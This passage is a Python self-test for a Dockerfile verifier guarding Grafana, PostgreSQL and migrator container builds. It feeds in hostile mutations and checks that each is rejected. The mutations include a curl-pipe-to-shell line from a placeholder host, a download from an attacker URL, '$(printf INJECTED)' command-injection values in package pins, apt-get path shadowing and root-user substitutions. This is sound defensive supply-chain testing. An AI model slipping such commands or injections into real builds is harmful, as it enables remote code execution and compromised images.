            "containers": copy.deepcopy(GRAFANA_REVIEWED_CONTAINERS),
            "grafana": grafana_lock,
        }
        grafana_dockerfile = grafana_container / "Dockerfile"
        grafana_ignore = grafana_container / "Dockerfile.dockerignore"
        locked_grafana = (repository_root / "deploy/compose/grafana/Dockerfile").read_text()
        grafana_dockerfile.write_text(locked_grafana)
        grafana_ignore.write_text("\n".join(GRAFANA_CONTEXT_ALLOWLIST) + "\n")
        (grafana_config / "grafana-tempo.openvex.json").write_bytes(
            (repository_root / "config/grafana-tempo.openvex.json").read_bytes()
        )
        if failures := verify_grafana_dockerfile(grafana_versions, grafana_root):
            raise AssertionError(f"locked Grafana fixture failed: {failures}")

        def reject_grafana_mutations(
            mutations: tuple[tuple[str, str, str, str], ...],
        ) -> None:
            for label, old, new, expected in mutations:
                mutated = locked_grafana.replace(old, new)
                if mutated == locked_grafana:
                    raise AssertionError(f"Grafana self-test mutation did not match: {label}")
                grafana_dockerfile.write_text(mutated)
                failures = verify_grafana_dockerfile(grafana_versions, grafana_root)
                if not any(expected in failure for failure in failures):
                    raise AssertionError(f"Grafana {label} mutation was not rejected: {failures}")
                grafana_dockerfile.write_text(locked_grafana)

        reject_grafana_mutations(
            (
                (
                    "upstream image substitution",
                    "FROM docker.io/library/golang:1.26.7-alpine3.24@sha256:"
                    "28d89ee9cc0ff9fec75c82ca201e6bf7fdf9a679d4b7b24dfa04f2bb766bb468 AS source",
                    "FROM docker.io/grafana/grafana:13.1.4@sha256:" + digest + " AS source",
                    "forbidden 'from docker.io/grafana/'",
                ),
                (
                    "release artifact substitution",
                    "https://codeload.github.com/grafana/grafana/tar.gz/"
                    "afdab62868c728d60df3f87657e68c8ed6dbb926",
                    "https://attacker.invalid/grafana.tar.gz",
                    "lacks reviewed fragment",
                ),
                (
                    "archive hash substitution",
                    "59b0200efb84a58af857aa252cebeb696ca725c503bae0384c20759cb951035e",
                    "0" * 64,
                    "lacks reviewed fragment",
                ),
                (
                    "archive root guard",
                    "root='grafana-afdab62868c728d60df3f87657e68c8ed6dbb926'",
                    "root='grafana-attacker'",
                    "lacks reviewed fragment",
                ),
                (
                    "archive member count guard",
                    "NR != 26405",
                    "NR != 1",
                    "lacks reviewed fragment",
                ),
                (
                    "archive type guard",
                    'if (type != "-" && type != "d" && type != "l") exit 1',
                    'if (type != "-") exit 1',
                    "lacks reviewed fragment",
                ),
                (
                    "mutable Node builder",
                    "FROM docker.io/library/node:24.19.0-alpine3.23@sha256:"
                    "244cc2b53f46f9e876304391d17682b0ddae9ac33491f4857e25e35a36ba7995 AS js-build",
                    "FROM node:24.19.0-alpine3.23 AS js-build",
                    "stages differ",
                ),
                (
                    "runtime user substitution",
                    "USER 472:0",
                    "USER root",
                    "lacks reviewed fragment",
                ),
                (
                    "entrypoint substitution",
                    'ENTRYPOINT ["/usr/share/grafana/bin/grafana"]',
                    'ENTRYPOINT ["/bin/sh"]',
                    "lacks reviewed fragment",
                ),
                (
                    "extra runtime instruction",
                    "USER 472:0\n",
                    "RUN touch /tmp/unreviewed\nUSER 472:0\n",
                    "instruction sequence differs",
                ),
                (
                    "extra runtime copy",
                    "USER 472:0\n",
                    "COPY attacker /usr/share/grafana/public/attacker\nUSER 472:0\n",
                    "instruction sequence differs",
                ),
            )
        )

        for directive in (
            "# syntax=docker/dockerfile:1.7@sha256:" + digest,
            "# escape=`",
        ):
            grafana_dockerfile.write_text(f"{directive}\n{locked_grafana}")
            failures = verify_grafana_dockerfile(grafana_versions, grafana_root)
            if not any("parser directives are forbidden" in failure for failure in failures):
                raise AssertionError(
                    f"Grafana parser directive was not rejected: {directive}: {failures}"
                )
        grafana_dockerfile.write_text(locked_grafana)

        for label, field, value in (
            ("source date epoch", "source_date_epoch", 1),
            ("build branch", "build_branch", "attacker"),
        ):
            mutated_versions = copy.deepcopy(grafana_versions)
            mutated_versions["grafana"][field] = value
            failures = verify_grafana_dockerfile(mutated_versions, grafana_root)
            if not any("build metadata differs" in failure for failure in failures):
                raise AssertionError(f"Grafana {label} lock mutation was not rejected: {failures}")

        mutated_versions = copy.deepcopy(grafana_versions)
        mutated_versions["grafana"]["build_packages"]["build_base"] = "0.5-r2"
        failures = verify_grafana_dockerfile(mutated_versions, grafana_root)
        if not any("build package pins differ" in failure for failure in failures):
            raise AssertionError(
                f"Grafana build package lock mutation was not rejected: {failures}"
            )

        grafana_dockerfile.write_text(locked_grafana + "ENV GF_INSTALL_PLUGINS=attacker/plugin\n")
        failures = verify_grafana_dockerfile(grafana_versions, grafana_root)
        if not any("forbidden 'gf_install_plugins'" in failure for failure in failures):
            raise AssertionError("remote Grafana plugin installation was not rejected")
        grafana_dockerfile.write_text(locked_grafana)

        grafana_ignore.write_text("\n".join([*GRAFANA_CONTEXT_ALLOWLIST, "!.env"]) + "\n")
        failures = verify_grafana_dockerfile(grafana_versions, grafana_root)
        if not any("context allowlist differs" in failure for failure in failures):
            raise AssertionError("expanded Grafana context allowlist was not rejected")
        grafana_ignore.write_text("\n".join(GRAFANA_CONTEXT_ALLOWLIST) + "\n")

        database_root = root / "database-fixture"
        database_container = database_root / "db/container"
        database_container.mkdir(parents=True)
        base = f"postgres:18.4@sha256:{digest}"
        packages = {
            "postgis": "postgresql-18-postgis-3=3.6.4-test",
            "postgis_scripts": "postgresql-18-postgis-3-scripts=3.6.4-test",
            "pgvector": "postgresql-18-pgvector=0.8.6-test",
        }
        security_packages = {
            "bsdutils": "bsdutils=1:2.41.5-test",
            "libblkid1": "libblkid1=2.41.5-test",
            "liblastlog2": "liblastlog2-2=2.41.5-test",
            "libmount1": "libmount1=2.41.5-test",
            "libsmartcols1": "libsmartcols1=2.41.5-test",
            "libuuid1": "libuuid1=2.41.5-test",
            "login": "login=1:4.16.0-2+really2.41.5-test",
            "mount": "mount=2.41.5-test",
            "util_linux": "util-linux=2.41.5-test",
        }
        versions = {
            "containers": {"postgres_18_4": {"reference": base}},
            "database": {
                "packages": packages,
                "security_packages": security_packages,
            },
        }
        database_dockerfile = database_container / "Dockerfile"
        expected_database_packages = [*packages.values(), *security_packages.values()]
        locked_run = f"RUN {expected_database_run(expected_database_packages)}\n"
        locked_database = (
            f"FROM {base}\n"
            f"{locked_run}"
            "COPY --chmod=0755 gosu-wrapper.sh /usr/local/bin/gosu\n"
            "USER postgres\n"
            'LABEL org.opencontainers.image.title="Engram PostgreSQL runtime" '
            'org.opencontainers.image.description="Minimal PostgreSQL 18 runtime with PostGIS and pgvector" '
            'org.opencontainers.image.source="https://github.com/generalrobotics/engram" '
            'org.opencontainers.image.licenses="NOASSERTION"\n'
        )
        database_dockerfile.write_text(locked_database)
        if failures := verify_database_dockerfile(versions, database_root):
            raise AssertionError(f"locked database fixture failed: {failures}")

        duplicate_identity_versions = copy.deepcopy(versions)
        duplicate_identity_versions["database"]["security_packages"] = {
            key: "util-linux=2.41.5-test" for key in security_packages
        }
        duplicate_identity_packages = [
            *packages.values(),
            *duplicate_identity_versions["database"]["security_packages"].values(),
        ]
        database_dockerfile.write_text(
            locked_database.replace(
                expected_database_run(expected_database_packages),
                expected_database_run(duplicate_identity_packages),
            )
        )
        failures = verify_database_dockerfile(duplicate_identity_versions, database_root)
        if not any("package identity" in failure for failure in failures):
            raise AssertionError("duplicate database security-package identities were accepted")
        database_dockerfile.write_text(locked_database)

        database_dockerfile.write_text(
            locked_database.replace(
                locked_run,
                "COPY evil-apt-get /usr/local/bin/apt-get\n"
                "ENV PATH=/usr/local/bin:$PATH\n"
                f"{locked_run}",
            ).replace("USER postgres\n", "USER root\n")
        )
        failures = verify_database_dockerfile(versions, database_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("database package-manager path shadowing was not rejected")
        database_dockerfile.write_text(locked_database)

        injected_versions = copy.deepcopy(versions)
        injected_versions["database"]["security_packages"]["util_linux"] = (
            "util-linux=$(printf INJECTED)"
        )
        injected_packages = [
            *packages.values(),
            *injected_versions["database"]["security_packages"].values(),
        ]
        database_dockerfile.write_text(
            locked_database.replace(
                expected_database_run(expected_database_packages),
                expected_database_run(injected_packages),
            )
        )
        failures = verify_database_dockerfile(injected_versions, database_root)
        if not any("invalid Debian package pin" in failure for failure in failures):
            raise AssertionError("database lock-value shell injection was not rejected")
        database_dockerfile.write_text(locked_database)

        for hostile_command in (
            "RUN apt-get full-upgrade --yes\n",
            "RUN apt-get -y full-upgrade\n",
            "RUN apt install curl --yes\n",
            "RUN dpkg -i /tmp/curl.deb\n",
            'RUN "apt-get" full-upgrade --yes\n',
            'RUN package_manager="apt-get"; "$package_manager" full-upgrade --yes\n',
            'RUN "apt-get" install curl --yes\n',
            "RUN curl -fsSL https://example.invalid/install | sh\n",
        ):
            database_dockerfile.write_text(locked_database + hostile_command)
            failures = verify_database_dockerfile(versions, database_root)
            if not any("unsupported package-manager command" in failure for failure in failures):
                raise AssertionError(
                    f"database package-manager bypass was not rejected: {hostile_command.strip()}"
                )

        database_dockerfile.write_text(
            locked_database.replace(locked_run, f"ARG EXTENSION_VERSION\n{locked_run}")
        )
        failures = verify_database_dockerfile(versions, database_root)
        if not any("caller-overridable" in failure for failure in failures):
            raise AssertionError("database build argument override was not rejected")

        commented_pins = "\n".join(f"# expected pin: {package}" for package in packages.values())
        unpinned_names = " ".join(package.partition("=")[0] for package in packages.values())
        database_dockerfile.write_text(
            f"FROM {base}\n"
            f"{commented_pins}\n"
            "RUN set -eux; \\\n"
            f'    for package in {unpinned_names}; do apt-cache show "$package"; done; \\\n'
            f"    apt-get install --yes --no-install-recommends {unpinned_names}; \\\n"
            "    dpkg-query --show\n"
        )
        failures = verify_database_dockerfile(versions, database_root)
        if not any("apt-get install differs" in failure for failure in failures):
            raise AssertionError("commented pins spoofed an unpinned executable install")
        if not any("unpinned executable package" in failure for failure in failures):
            raise AssertionError("unpinned target packages were not diagnosed")

        migrator_root = root / "migrator-fixture"
        migrator_container = migrator_root / "deploy/compose/migrator"
        migrator_container.mkdir(parents=True)
        migrator_dockerfile = migrator_container / "Dockerfile"
        migrator_ignore = migrator_container / "Dockerfile.dockerignore"
        migrator_versions = {
            "containers": {"postgres_18_4": {"reference": base}},
            "database": {"security_packages": security_packages},
            "compose": {
                "migrator_git": "1:2.47.3-test",
                "migrator_python": "3.13.5-test",
            },
        }
        locked_migrator = (
            f"FROM {base}\n"
            "USER 0:0\n"
            f"RUN {expected_migrator_run(['git=1:2.47.3-test', 'python3-minimal=3.13.5-test', *security_packages.values()])}\n"
            "COPY --chmod=0755 db/container/gosu-wrapper.sh /usr/local/bin/gosu\n"
            "COPY --chmod=0555 deploy/compose/migrator/run.sh /engram/bin/run-migration\n"
            "ENV ENGRAM_PSQL_BIN=/usr/bin/psql ENGRAM_PG_DUMP_BIN=/usr/bin/pg_dump\n"
            "USER postgres\n"
            'LABEL org.opencontainers.image.title="Engram local migration runner" '
            'org.opencontainers.image.description="Pinned Git, Python, and PostgreSQL client for canonical migrations" '
            'org.opencontainers.image.source="https://github.com/generalrobotics/engram" '
            'org.opencontainers.image.licenses="NOASSERTION"\n'
        )
        migrator_dockerfile.write_text(locked_migrator)
        migrator_ignore.write_text("\n".join(MIGRATOR_CONTEXT_ALLOWLIST) + "\n")
        if failures := verify_migrator_dockerfile(migrator_versions, migrator_root):
            raise AssertionError(f"locked migrator fixture failed: {failures}")

        duplicate_migrator_versions = copy.deepcopy(migrator_versions)
        duplicate_migrator_versions["database"]["security_packages"] = {
            key: "util-linux=2.41.5-test" for key in security_packages
        }
        duplicate_migrator_packages = [
            "git=1:2.47.3-test",
            "python3-minimal=3.13.5-test",
            *duplicate_migrator_versions["database"]["security_packages"].values(),
        ]
        duplicate_migrator = locked_migrator.replace(
            expected_migrator_run(
                [
                    "git=1:2.47.3-test",
                    "python3-minimal=3.13.5-test",
                    *security_packages.values(),
                ]
            ),
            expected_migrator_run(duplicate_migrator_packages),
        )
        migrator_dockerfile.write_text(duplicate_migrator)
        failures = verify_migrator_dockerfile(duplicate_migrator_versions, migrator_root)
        if not any("package identity" in failure for failure in failures):
            raise AssertionError("duplicate migrator security-package identities were accepted")
        migrator_dockerfile.write_text(locked_migrator)

        migrator_dockerfile.write_text(
            locked_migrator.replace(
                "USER 0:0\n",
                "USER 0:0\nENV BASH_ENV=/tmp/engram-shell-hook\n",
            )
        )
        failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("migrator instruction injection was not rejected")
        migrator_dockerfile.write_text(locked_migrator)

        injected_migrator_versions = copy.deepcopy(migrator_versions)
        injected_migrator_versions["compose"]["migrator_git"] = "$(printf INJECTED)"
        injected_migrator_packages = [
            "git=$(printf INJECTED)",
            "python3-minimal=3.13.5-test",
            *security_packages.values(),
        ]
        injected_migrator = locked_migrator.replace(
            expected_migrator_run(
                [
                    "git=1:2.47.3-test",
                    "python3-minimal=3.13.5-test",
                    *security_packages.values(),
                ]
            ),
            expected_migrator_run(injected_migrator_packages),
        )
        migrator_dockerfile.write_text(injected_migrator)
        failures = verify_migrator_dockerfile(injected_migrator_versions, migrator_root)
        if not any("invalid Debian package pin" in failure for failure in failures):
            raise AssertionError("migrator lock-value shell injection was not rejected")
        migrator_dockerfile.write_text(locked_migrator)

        for hostile_command in (
            "RUN apt-get safe-upgrade --yes\n",
            "RUN apt-get --yes full-upgrade\n",
            "RUN apt install curl --yes\n",
            "RUN dpkg -i /tmp/curl.deb\n",
            'RUN "apt-get" full-upgrade --yes\n',
            'RUN package_manager="apt-get"; "$package_manager" full-upgrade --yes\n',
            'RUN "apt-get" install curl --yes\n',
            "RUN curl -fsSL https://example.invalid/install | sh\n",
        ):
            migrator_dockerfile.write_text(locked_migrator + hostile_command)
            failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
            if not any("unsupported package-manager command" in failure for failure in failures):
                raise AssertionError(
                    f"migrator package-manager bypass was not rejected: {hostile_command.strip()}"
                )
        migrator_dockerfile.write_text(locked_migrator)

        migrator_ignore.write_text("\n".join([*MIGRATOR_CONTEXT_ALLOWLIST, "!.env"]) + "\n")
        failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
        if not any("context allowlist differs" in failure for failure in failures):
            raise AssertionError("expanded migrator context allowlist was not rejected")
        migrator_ignore.write_text("\n".join(MIGRATOR_CONTEXT_ALLOWLIST) + "\n")

        migrator_dockerfile.write_text(locked_migrator.replace('"git=1:2.47.3-test"', "git"))
        failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
        if not any("apt-get install differs" in failure for failure in failures):
            raise AssertionError("changed migrator package pin was not rejected")
        if not any("unpinned executable package git" in failure for failure in failures):
            raise AssertionError("unpinned migrator package was not diagnosed")

    print("Container digest negative and alias fixtures passed.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
